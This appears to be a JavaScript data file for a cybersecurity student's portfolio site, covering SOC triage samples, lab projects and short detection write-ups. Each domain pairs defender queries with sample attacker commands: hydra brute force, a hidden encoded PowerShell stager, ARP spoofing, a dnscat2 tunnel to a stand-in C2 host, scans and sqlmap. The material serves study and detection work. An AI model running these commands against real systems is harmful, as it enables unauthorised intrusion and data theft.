export const PROFILE = {
  name: 'Ebenezer Paul G',
  handle: 'ebenezerpaul10',
  headline: 'Cybersecurity Student & Aspiring Security Analyst',
  institution: 'Karunya Institute of Technology and Sciences',
  location: 'Singanallur, Coimbatore',
  timezone: 'IST (Asia/Kolkata · UTC+5:30)',
  osPrimary: 'Kali Linux (Hyprland Wayland)',
  osSecondary: 'Windows (Dual-Boot)',
  email: 'ebenezerpaul787@gmail.com',
  phone: '+91 79045 09223',
  github: 'https://github.com/ebenezerpaul10',
  linkedin: 'https://www.linkedin.com/in/ebenezer-paul-dev',
  resumeUrl: './assets/Ebenezer_Paul_G_Resume.pdf',
  availability: 'Available for Internships & Security Analyst Roles',
};

export const SOC_EVENTS = [
  {
    sev: 'HIGH',
    cls: 'high',
    mitre: 'T1059.001',
    source: 'SYSMON-01',
    msg: 'powershell.exe -EncodedCommand JABz...',
    time: '00:14s',
    verdict:
      'TRUE POSITIVE ESCALATION [MITRE T1059.001]: Decode Base64 payload, correlate parent process (winword/cmd), inspect Sysmon Event ID 3 outbound socket, and isolate endpoint if C2 confirmed.',
  },
  {
    sev: 'MED',
    cls: 'med',
    mitre: 'T1110.001',
    source: 'AUTH.LOG',
    msg: '48 failed sshd attempts from 185.220.101.x -> Accepted publickey?',
    time: '00:29s',
    verdict:
      'TRIAGE PIVOT [MITRE T1110.001]: Automated scanner noise if zero Event 4624/Accepted follows. Escalate immediately if single success appears from same ASN within +/-15m.',
  },
  {
    sev: 'MED',
    cls: 'med',
    mitre: 'T1046',
    source: 'SURICATA',
    msg: 'ET SCAN: Sequential SYN sweep across top 100 ports (-sS -T4)',
    time: '00:41s',
    verdict:
      'RECON DETECTED [MITRE T1046]: Correlate source IP against authorized vulnerability scan schedule; block at UFW/perimeter if external.',
  },
  {
    sev: 'HIGH',
    cls: 'high',
    mitre: 'T1071.004',
    source: 'TSHARK-DNS',
    msg: '60s +/-2s periodic TXT queries to high-entropy hex subdomain',
    time: '00:58s',
    verdict:
      'C2 BEACONING SUSPECT [MITRE T1071.004]: Regular inter-arrival jitter + base32/hex subdomain entropy indicates DNS tunneling. Extract full PCAP conversation and check host process.',
  },
  {
    sev: 'LOW',
    cls: 'low',
    mitre: 'CIS-5.2',
    source: 'WAZUH-FIM',
    msg: '/etc/ssh/sshd_config checksum verified (PermitRootLogin no)',
    time: '01:12s',
    verdict:
      'BASELINE HEALTHY [CIS-5.2]: Linux hardening control intact. No unauthorized privilege escalation or persistence modification detected.',
  },
];

export const DOMAINS_DETAIL = [
  {
    code: 'DOMAIN 01 // BLUE TEAM OPS',
    title: 'SOC & Threat Monitoring',
    accent: '#34d399',
    summary:
      'Ingesting Linux auth logs and Windows Sysmon telemetry into Wazuh and Splunk to separate noisy scanner traffic from genuine credential compromise and persistence.',
    defenderLabel: 'WHAT THE ANALYST DETECTS (SIEM / SYSMON)',
    defenderTrace:
      'index=security (EventCode=4625 OR EventCode=4624)\n| stats count(eval(EventCode=4625)) as fails, count(eval(EventCode=4624)) as ok by src_ip\n| where fails > 20 AND ok > 0\n// Pivot -> Sysmon Event ID 1 (ProcessCreate) + ID 3 (NetworkConnect)',
    attackerLabel: 'WHAT THE ATTACKER EXECUTES',
    attackerTrace:
      '$ hydra -L users.txt -P rockyou.txt ssh://10.10.10.42 -t 4\n$ powershell.exe -NoP -NonI -W Hidden -Enc <base64_stager>',
    signals: [
      'Windows Event IDs 4624 / 4625 / 4688 & Sysmon 1 / 3 correlation',
      'MITRE ATT&CK technique tagging & L1 containment runbooks',
      'SSH auth.log burst vs. successful ASN login pivots',
    ],
    tools: ['Wazuh', 'Splunk', 'Sysmon', 'Suricata', 'Linux Logs'],
  },
  {
    code: 'DOMAIN 02 // PACKET WIRE',
    title: 'Network & Wi-Fi Security',
    accent: '#38bdf8',
    summary:
      'Inspecting raw PCAPs and live wire traffic to expose DNS tunneling entropy, periodic C2 callbacks, ARP spoofing bursts, and strict firewall posture.',
    defenderLabel: 'WHAT THE ANALYST DETECTS (TSHARK / SURICATA)',
    defenderTrace:
      '$ tshark -r capture.pcap -Y "dns.flags.response == 0" -T fields -e frame.time_relative -e ip.src -e dns.qry.name\n$ tshark -r capture.pcap -q -z conv,ip | head -n 20\n// Flag: periodic 60s +/- jitter + high-entropy subdomain labels',
    attackerLabel: 'WHAT THE ATTACKER EXECUTES',
    attackerTrace:
      '$ arpspoof -i wlan0 -t 192.168.1.10 192.168.1.1\n$ dnscat2 --dns server=c2.attacker.tld --secret=key',
    signals: [
      'Protocol hierarchy & endpoint conversation baselining',
      'DNS inter-arrival beacon interval & TXT ratio analysis',
      'UFW / iptables strict egress and service isolation',
    ],
    tools: ['Wireshark', 'tshark', 'Tcpdump', 'Suricata', 'Snort'],
  },
  {
    code: 'DOMAIN 03 // EXPOSURE AUDIT',
    title: 'VAPT & Enumeration',
    accent: '#eab308',
    summary:
      'Controlled host discovery, service fingerprinting, and vulnerability validation in isolated lab targets — mapping every probe directly to IDS log signatures.',
    defenderLabel: 'WHAT THE ANALYST DETECTS (IDS / FIREWALL LOGS)',
    defenderTrace:
      '$ tail -f /var/log/suricata/fast.log | grep -i "SCAN"\n[Alert] ET SCAN Nmap Scripting Engine User-Agent Detected\n[Alert] ET SCAN Potential SSH Scan OUTBOUND',
    attackerLabel: 'WHAT THE ATTACKER EXECUTES',
    attackerTrace:
      '$ nmap -sS -sV -sC -Pn --top-ports 100 10.10.10.0/24\n$ masscan -p1-65535 10.10.10.0/24 --rate=1000',
    signals: [
      'TCP half-open SYN state & NSE script fingerprint recognition',
      'Banner grabbing & misconfigured service exposure remediation',
      'Bridging pentest enumeration directly to Sigma/Snort rules',
    ],
    tools: ['Nmap', 'Masscan', 'Netcat', 'Metasploit', 'Hydra'],
  },
  {
    code: 'DOMAIN 04 // INCIDENT RESPONSE',
    title: 'DFIR & Memory Forensics',
    accent: '#c084fc',
    summary:
      'Reconstructing incident timelines from volatile RAM dumps, disk artifacts, and packet streams to uncover injected processes and lateral movement.',
    defenderLabel: 'WHAT THE ANALYST DETECTS (VOLATILITY / AUTOPSY)',
    defenderTrace:
      '$ vol -f memdump.raw windows.pstree\n$ vol -f memdump.raw windows.malfind\n$ vol -f memdump.raw windows.netscan\n// Isolate hollow processes, RWX regions & unbacked sockets',
    attackerLabel: 'WHAT THE ATTACKER EXECUTES',
    attackerTrace:
      '// Reflective DLL injection into svchost.exe\n// Clearing Security.evtx -> leaves Event ID 1102 audit trail',
    signals: [
      'Volatile process tree, DLL & handle anomaly hunting',
      'Disk timeline artifact recovery & persistence carving',
      'Structured IOC extraction scripts in Python',
    ],
    tools: ['Volatility', 'Autopsy', 'tshark', 'Python'],
  },
  {
    code: 'DOMAIN 05 // WEB APPSEC',
    title: 'Application Security',
    accent: '#d4a853',
    summary:
      'Intercepting HTTP(S) traffic, replaying session/JWT flows, fuzzing endpoints, and validating OWASP Top-10 flaws with secure code fixes.',
    defenderLabel: 'WHAT THE ANALYST DETECTS (WAF / APP LOGS)',
    defenderTrace:
      '// Burp / WAF anomaly signatures:\n401/403 spike -> sequential /api/v1/users/{id} IDOR probe\nSQLi payload attempt -> enforce parameterized prepared statements',
    attackerLabel: 'WHAT THE ATTACKER EXECUTES',
    attackerTrace:
      '$ ffuf -u https://target.lab/FUZZ -w common.txt -mc 200,403\n$ sqlmap -u "https://target.lab/item?id=4" --batch --dbs',
    signals: [
      'IDOR, broken auth & JWT/session tampering verification',
      'Targeted endpoint & parameter fuzzing workflows',
      'Input validation & parameterized-query remediation',
    ],
    tools: ['Burp Suite', 'FFUF', 'Gobuster', 'SQLMap', 'JavaScript'],
  },
];

export const LAB_PROJECTS = [
  {
    id: 'soc-siem-triage',
    num: '01',
    title: 'SOC SIEM Alert Triage & Detection Lab',
    category: 'SOC / Blue Team',
    year: '2026',
    pipeline: ['Linux Auth + Sysmon', 'Wazuh / Splunk', 'Correlation Rules', 'L1 Incident Notes'],
    metric: 'MITRE T1059 / T1110',
    problem:
      'High-volume scanner noise buries encoded PowerShell execution and real SSH brute-force pivots inside enterprise logs.',
    approach:
      'Ingested Linux auth.log and Windows Sysmon (IDs 1, 3) into Wazuh/Splunk, writing correlation rules linking 4625/4624 windows to child processes.',
    result: '4+ MITRE ATT&CK L1 detection rules & containment runbooks validated in lab.',
    githubUrl: 'https://github.com/ebenezerpaul10',
    writeupId: 'soc-triage-playbook',
    summary:
      'Simulated enterprise detection pipeline ingesting Linux auth logs and Windows Sysmon events into Wazuh/Splunk to surface brute-force bursts, encoded PowerShell, and persistence attempts.',
    highlights: [
      'Authored custom correlation rules to separate benign admin noise from credential-stuffing spikes.',
      'Built repeatable L1 triage checklists mapping raw event IDs (4625, 4688, Sysmon 1/3) to MITRE ATT&CK techniques.',
      'Practiced end-to-end incident notes: scope, timeline, IOCs, and containment steps.',
    ],
    stack: ['Wazuh', 'Splunk', 'Sysmon', 'Suricata', 'Linux Logs'],
  },
  {
    id: 'pcap-threat-hunt',
    num: '02',
    title: 'PCAP Threat Hunting & Traffic Forensics',
    category: 'Network & DFIR',
    year: '2026',
    pipeline: ['Raw PCAP Capture', 'tshark / Wireshark', 'Entropy & Jitter', 'IOC Timeline'],
    metric: 'DNS C2 + ARP Hunt',
    problem:
      'Low-and-slow DNS tunneling beacons and local ARP spoofing bursts blend effortlessly into multi-host capture traffic.',
    approach:
      'Combined Wireshark display filters with automated tshark frequency pipelines and Python scripts to isolate 60s jitter beacons and hex subdomains.',
    result: 'Under-30s scripted extraction of anomalous queried base domains & HTTP/SMB payloads.',
    githubUrl: 'https://github.com/ebenezerpaul10',
    writeupId: 'dns-beaconing-pcap',
    summary:
      'Deep packet capture investigation workflow isolating anomalous DNS query entropy, periodic C2 beaconing intervals, and unencrypted credential leaks across multi-host captures.',
    highlights: [
      'Used Wireshark display filters and tshark CLI pipelines to extract suspicious HTTP payloads and SMB transfers.',
      'Reconstructed attacker lateral movement timelines from SYN/ACK handshake anomalies and ARP spoofing bursts.',
      'Automated quick IOC summary extraction with Python & Tcpdump.',
    ],
    stack: ['Wireshark', 'tshark', 'Tcpdump', 'Python', 'Netcat'],
  },
  {
    id: 'owasp-appsec-recon',
    num: '03',
    title: 'OWASP Top-10 Web Recon & Interception Lab',
    category: 'AppSec / Offensive',
    year: '2026',
    pipeline: ['Gobuster / FFUF', 'Burp Repeater', 'Auth / IDOR / SQLi', 'Patch Verification'],
    metric: 'OWASP Top-10 Audits',
    problem:
      'Broken object-level authorization (IDOR), weak JWT validation, and SQL injection vectors expose sensitive API routes.',
    approach:
      'Enumerated endpoints with Gobuster/FFUF before replaying mutated auth headers and payloads via Burp Repeater and verifying parameterized fixes.',
    result: 'Reproducible PoC verification checklists mapped directly to server-side patches.',
    githubUrl: 'https://github.com/ebenezerpaul10',
    writeupId: 'nmap-firewall-logs',
    summary:
      'Hands-on web security assessment environment focused on request tampering, broken access control (IDOR), SQL injection verification, and directory enumeration.',
    highlights: [
      'Intercepted and replayed JWT/session requests in Burp Suite Repeater & Intruder.',
      'Combined Gobuster and FFUF wordlists for endpoint discovery before manual parameter fuzzing.',
      'Documented proof-of-concept steps paired with input-validation and parameterized-query fixes.',
    ],
    stack: ['Burp Suite', 'FFUF', 'Gobuster', 'SQLMap', 'JavaScript'],
  },
  {
    id: 'kali-hyprland-workstation',
    num: '04',
    title: 'Hardened Kali Hyprland + Dual-Boot Setup',
    category: 'System Hardening',
    year: '2026',
    pipeline: ['Kali Wayland (Hyprland)', 'Windows 11 Dual-Boot', 'UFW / SSH Hygiene', 'Dotfiles'],
    metric: 'Dual-OS Isolation',
    problem:
      'Overlapping floating tools and mixed host environments slow live triage and risk contaminating target artifacts.',
    approach:
      'Engineered a Wayland Hyprland tiling environment cleanly partitioned alongside Windows 11 with UFW egress rules and automated Bash dotfiles.',
    result: 'Zero-overlap 3-workspace triage layout separating PCAP, shell, and Windows Sysmon analysis.',
    githubUrl: 'https://github.com/ebenezerpaul10',
    writeupId: 'kali-hyprland-dualboot',
    summary:
      'Daily-driver dual-boot security workstation running Kali Linux under the Hyprland Wayland compositor alongside Windows, tuned for fast keyboard-driven analysis and clean OS isolation.',
    highlights: [
      'Configured tiled terminal workspaces for simultaneous packet capture, recon, and documentation.',
      'Maintained strict firewall defaults, clean SSH key hygiene, and separated offensive/testing VMs.',
      'Automated environment bootstrap and dotfiles with Bash & Git.',
    ],
    stack: ['Kali Linux', 'Hyprland', 'Windows Dual-Boot', 'Bash', 'Git'],
  },
];

export const SKILL_GROUPS = [
  {
    category: 'Network & Recon',
    items: [
      { name: 'Nmap', role: 'Host discovery, service & NSE script scanning' },
      { name: 'Wireshark', role: 'GUI deep packet inspection & stream carving' },
      { name: 'tshark', role: 'Scriptable CLI PCAP filtering & field extraction' },
      { name: 'Tcpdump', role: 'Lightweight raw traffic capture on Linux' },
      { name: 'Netcat', role: 'TCP/UDP probing, banner grabbing & listeners' },
      { name: 'Masscan', role: 'High-speed asynchronous port sweeps' },
    ],
  },
  {
    category: 'SOC, Blue Team & DFIR',
    items: [
      { name: 'Splunk', role: 'SPL log search, dashboards & alert correlation' },
      { name: 'Wazuh', role: 'Host-based telemetry, FIM & SIEM alerting' },
      { name: 'Suricata', role: 'Network IDS/IPS signature & EVE JSON logging' },
      { name: 'Snort', role: 'Packet-level intrusion rules & traffic matching' },
      { name: 'Sysmon', role: 'Granular Windows process & network telemetry' },
      { name: 'Autopsy', role: 'Disk image artifact recovery & timeline analysis' },
      { name: 'Volatility', role: 'RAM forensics, injected process & handle hunting' },
    ],
  },
  {
    category: 'Offensive & Web AppSec',
    items: [
      { name: 'Burp Suite', role: 'HTTP(S) proxy, Repeater & auth flow auditing' },
      { name: 'Metasploit', role: 'Controlled vulnerability validation in lab targets' },
      { name: 'Gobuster', role: 'Directory, vhost & DNS brute-force enumeration' },
      { name: 'FFUF', role: 'Fast web parameter & endpoint fuzzing' },
      { name: 'SQLMap', role: 'Automated SQL injection detection & verification' },
      { name: 'Hydra', role: 'Authentication resilience & lockout testing' },
      { name: 'John the Ripper', role: 'Password hash auditing & policy strength checks' },
    ],
  },
  {
    category: 'Systems & Scripting',
    items: [
      { name: 'Kali Linux (Hyprland)', role: 'Primary Wayland tiling security environment' },
      { name: 'Windows', role: 'Dual-boot target testing & Sysmon/Event Log analysis' },
      { name: 'Python', role: 'Security automation, socket tools & log parsers' },
      { name: 'Bash', role: 'CLI pipelines, recon chaining & system hardening' },
      { name: 'C / C++', role: 'Low-level systems & memory concepts' },
      { name: 'JavaScript', role: 'Web mechanics, DOM security & frontend tooling' },
      { name: 'Git', role: 'Version-controlled workflows & lab documentation' },
    ],
  },
];

export const CORE_DUMP_ENTRIES = [
  {
    id: 'dns-beaconing-pcap',
    code: '0x01 // PCAP FORENSICS',
    title: 'Anatomizing a Suspicious PCAP: DNS Beaconing vs Normal Traffic',
    readTime: '3 MIN READ',
    excerpt: 'How to spot periodic C2 callbacks and high-entropy subdomain tunneling inside noisy enterprise captures.',
    content: [
      'When triaging an unfamiliar packet capture, jumping straight into raw TCP payloads causes tunnel vision. Start from protocol hierarchy and endpoint conversations to establish baseline traffic.',
      'Normal DNS traffic is bursty and tied to browser or OS service activity. Suspicious DNS tunneling or C2 beaconing reveals itself through consistent inter-arrival intervals (e.g., every 60s +/- jitter), unusually long hex/base32 subdomain labels, and high NXDOMAIN or TXT record ratios.',
      'By piping tshark into quick frequency distributions, an analyst can isolate the top anomalous queried base domains in under 30 seconds before pivoting into host process telemetry.',
    ],
    commands: [
      'tshark -r capture.pcap -Y "dns.flags.response == 0" -T fields -e frame.time_relative -e ip.src -e dns.qry.name',
      'tshark -r capture.pcap -q -z conv,ip | head -n 20',
    ],
  },
  {
    id: 'soc-triage-playbook',
    code: '0x02 // SOC PLAYBOOK',
    title: 'L1 Alert Triage: Separating Brute-Force Noise from Compromise',
    readTime: '4 MIN READ',
    excerpt: 'A practical 4-step decision tree for turning noisy failed-login alerts into confident true-positive escalations.',
    content: [
      'Every internet-facing SSH or RDP port attracts automated scanners. A spike in Event ID 4625 or /var/log/auth.log failures alone is rarely a crisis — the pivot happens when failures immediately precede a single successful login (Event ID 4624 / Accepted password) from the same ASN or subnet.',
      'Step 1: Verify source IP reputation and whether the target account is valid or disabled. Step 2: Check a +/-15 minute window for a successful auth or MFA prompt.',
      'Step 3: Inspect child processes via Sysmon Event ID 1 (whoami, net user, encoded PowerShell) and outbound network connections (Sysmon Event ID 3). Step 4: Document timeline, isolate host if confirmed, and tune threshold rules.',
    ],
    commands: [
      'index=security EventCode=4625 | stats count by src_ip, TargetUserName | where count > 20',
      'grep -E "Failed|Accepted" /var/log/auth.log | tail -n 40',
    ],
  },
  {
    id: 'kali-hyprland-dualboot',
    code: '0x03 // WORKSTATION',
    title: 'Why I Run Kali Linux on Hyprland (With Windows Dual-Boot)',
    readTime: '3 MIN READ',
    excerpt: 'Organizing a keyboard-first Wayland tiling environment for packet analysis, recon, and dual-OS lab testing.',
    content: [
      'During live lab investigations, overlapping floating windows slow you down. Hyprland’s dynamic tiling lets me keep Wireshark or Burp Suite on workspace 1, multi-pane tmux/Nmap terminals on workspace 2, and markdown incident notes on workspace 3 with instant keybind switching.',
      'Maintaining Windows on a separate dual-boot partition gives me hands-on familiarity with both sides of the enterprise landscape: Linux CLI tooling and native Windows Event Viewer, Sysmon telemetry, PowerShell behavior, and Registry artifacts.',
    ],
    commands: [
      'hyprctl workspaces -j | jq ".[].name"',
      'sudo ss -tunapl | grep LISTEN',
    ],
  },
  {
    id: 'nmap-firewall-logs',
    code: '0x04 // RECON & DETECTION',
    title: 'Nmap Scan Signatures: What Defenders Actually See in Logs',
    readTime: '3 MIN READ',
    excerpt: 'Connecting offensive enumeration flags (-sS, -sV, -T4) directly to Suricata/Snort alert triggers.',
    content: [
      'Learning offensive tools makes you a sharper Blue Team analyst. Running default Nmap -sV or -T4 scans against a Suricata-monitored segment immediately illuminates how fast sequential SYN packets across high ports trip ET SCAN signatures.',
      'Understanding TCP half-open states, user-agent strings during NSE HTTP scripts, and timing templates bridges the gap between pentesting and SOC detection engineering.',
    ],
    commands: [
      'nmap -sS -sV -Pn --top-ports 100 10.10.10.0/24',
      'tail -f /var/log/suricata/fast.log | grep -i "SCAN"',
    ],
  },
];

export const EDUCATION_TIMELINE = [
  {
    period: 'PRESENT // COIMBATORE',
    title: 'B.Tech in Cybersecurity',
    org: 'Karunya Institute of Technology and Sciences',
    detail:
      'Studying network defense engineering, incident response methodologies, host hardening, and security operations.',
  },
  {
    period: 'ONGOING // LAB TRACK',
    title: 'SOC Detection, DFIR & Packet Hunting Bench',
    org: 'Self-Hosted Wazuh · Splunk · Suricata · Volatility Lab',
    detail:
      'Building correlation rules for Sysmon Event IDs 1/3, triaging raw PCAP captures with tshark, and extracting volatile RAM indicators.',
  },
  {
    period: 'DAILY STATION // DUAL-OS',
    title: 'Kali Linux (Hyprland Wayland) + Windows 11',
    org: 'Tiled Analyst Workstation & Enterprise Telemetry Target',
    detail:
      'Running isolated Wayland workspaces alongside native Windows Event Viewer and Sysmon telemetry validation.',
  },
];

export const TRAINING_PLATFORMS = [
  {
    code: 'TRACK 01 // SOC LEVEL 1',
    platform: 'TryHackMe',
    focus: 'Pre-Security, SOC Level 1 & Digital Forensics',
    status: 'ACTIVE LAB TRACK',
    skills: ['SIEM Triage', 'Phishing Analysis', 'Windows Event Logs', 'MITRE ATT&CK'],
    url: 'https://tryhackme.com/',
    badgeLabel: 'EXPLORE PATHS ↗',
  },
  {
    code: 'TRACK 02 // ENUMERATION & DEFENSE',
    platform: 'Hack The Box',
    focus: 'Starting Point, Footprinting & Linux/Windows Analysis',
    status: 'HANDS-ON LABS',
    skills: ['Nmap', 'Service Discovery', 'Traffic Captures', 'Privilege Auditing'],
    url: 'https://www.hackthebox.com/',
    badgeLabel: 'PLATFORM TRACK ↗',
  },
  {
    code: 'TRACK 03 // WEB APPSEC',
    platform: 'PortSwigger Academy',
    focus: 'OWASP Top-10, Burp Repeater & Authentication Testing',
    status: 'PRACTICAL LABS',
    skills: ['SQLi', 'IDOR / Access Control', 'Session / JWT', 'Request Smuggling'],
    url: 'https://portswigger.net/web-security',
    badgeLabel: 'LAB ACADEMY ↗',
  },
  {
    code: 'TRACK 04 // HOME SOC LABS',
    platform: 'Self-Hosted Pipelines',
    focus: 'Wazuh + Splunk SIEM + Suricata Packet Capture Bench',
    status: 'VERIFIED REPOS',
    skills: ['Correlation Rules', 'tshark Filters', 'UFW Hygiene', 'IOC Timelines'],
    url: 'https://github.com/ebenezerpaul10',
    badgeLabel: 'GITHUB REPOS ↗',
  },
];

